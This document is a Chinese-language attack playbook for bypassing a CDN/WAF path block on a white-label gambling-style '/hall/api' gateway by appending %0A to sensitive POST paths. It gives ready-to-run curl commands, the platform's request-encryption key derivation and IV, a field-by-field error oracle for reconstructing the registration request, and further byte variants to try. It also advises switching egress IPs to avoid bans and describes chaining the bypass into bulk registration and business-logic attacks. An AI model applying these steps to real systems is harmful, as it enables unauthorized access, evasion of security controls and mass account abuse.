# 边缘「POST+敏感路径」封禁 → 尾部 %0A(LF) 路径变体绕过

## 适用面
- 目标为 WG-lobby 系白标资金盘 /hall/api 网关（Go BFF + siteCode 白标，前端 rolldown/Vite SPA），
  前置 CDN/边缘 WAF 对少数敏感路径做「精确路径 + POST」封禁。
- 同类形态可推广到任何「边缘按字面路径匹配、后端框架忽略路径尾控制字节」的组合：
  边缘匹配不到规则 → 放行；后端 trim 后再路由 → 仍进 handler。

## 前置条件
1. 目标可达（落地域或源站 IP 直连；本机有代理时加 `--noproxy '*'`，否则可能拿到代理页造成假 200）。
2. 匿名 `GET /hall/api/gohal/getSysInfo?os_type=4`（仅 siteCode 头）下发 `staticToken`。
3. 请求头三件套：`siteCode:<租户号>`、`currency:<该租户启用币种，资金盘常见 USDT>`、`token:<staticToken>`。
4. 请求体按平台规则加密并置 `x-data-mode: chipher`：
   - `k1 = md5(token + md5hex(token))[2:18]`（16 字节 ASCII）
   - `IV = 5421698523412578`
   - `AES-128-CBC + ZeroPadding`，再 base64

## 第一步：基线，确认是「边缘拦」不是「接口没」
```bash
curl -sS -k --http1.1 --path-as-is -D- -o - \
  -X POST "https://TARGET/hall/api/member/register" \
  -H 'siteCode: <租户号>' -H 'currency: USDT' \
  -H 'token: <STATIC_TOKEN>' -H 'Content-Type: text/plain' \
  -H 'x-data-mode: chipher' --data-binary @body.b64
```
判据（三条同时成立）：
- `HTTP/1.1 403`，`Content-Length` 极短（本例 13，正文 `403 forbidden`）；
- 响应头出现 CDN 追踪头（本例 `X-Azure-Ref`）；
- **没有**后端服务器标识头（本例无 `X-Saas-Server-Id`）⇒ 请求未进入应用层。

## 第二步：只把路径尾部加一个 %0A，其余一字不改
```bash
curl -sS -k --http1.1 --path-as-is -D- -o - \
  -X POST "https://TARGET/hall/api/member/register%0a" \
  -H 'siteCode: <租户号>' -H 'currency: USDT' \
  -H 'token: <STATIC_TOKEN>' -H 'Content-Type: text/plain' \
  -H 'x-data-mode: chipher' --data-binary @body.b64
```
期望：
```http
HTTP/1.1 200 OK
{"errorCode":41002006,"code":2006,"msg":"loginId is a required field"}
```
连发 3 次一致；同一规则下的第二路径 `/hall/api/member/check/register%0a` 亦 200 同文案
（证明不是单点通配，而是整条规则族可绕）。

## 第三步：用「is a required field」做字段级 oracle，收敛注册体契约
业务后端先校验必填、再校验值域，因此每补一个键就换来一条新文案，可逐键反推契约：

| 请求体（明文，加密前） | 回显 |
|---|---|
| `{"loginId":"<test-email>"}` | `pkgId is a required field` |
| `{"loginId":"...","pkgId":1}` | `clientType is a required field` |
| `{"loginId":"...","pkgId":1,"clientType":5}` | code 1128「用户名不能为空」 |
| `{...,"platformId":"zzcanary188"}` | code 1032「当前币种不可用，请重新选择币种。」 |

结论：契约顺序为 `loginId → pkgId(int) → clientType(int) → platformId → email`；
到达 1128/1032 说明已穿过参数解析层进入业务校验层，注册主通路与校验通路均打开。

## 判据与常见失败原因
- **客户端归一化**：requests/curl 可能把 `%0a` 解码或裁掉，必须 `--path-as-is` + 原始 HTTP/1.1，
  或直接用 raw socket 发送；必要时同时关掉环境代理。
- **变体矩阵**：`%0a` 之外依次试 `%0d`、`%09`、`;%0a`、`%00`、`%20`；
  成功模式通常是"边缘不匹配、后端忽略/裁剪"，只有一端生效才回 200。
- **假 200**：200 但 body 是 HTML/代理页 → 是出口代理或 CDN 页面，先抓根域基线排除。
- **体没加密对**：会得到解密失败/参数错误，而不是 `xxx is a required field`；
  此时先核对 k1 派生与 ZeroPadding（不是 PKCS7）。
- **别在原地狂试**：同一出口高频打敏感路径易触发 IP 级封禁，命中即换出口并记录变体成功率。

## 影响
- 边缘对敏感端点（注册/登录/下单/上传/提现）的「方法+路径」封禁整体失效；
  绕过后的端点可直接做参数 oracle、批量注册、以及后续业务态攻击。
- 配合该平台其他已知面（匿名 staticToken、平台级 signKey、bffApi 代调）可组成完整利用链。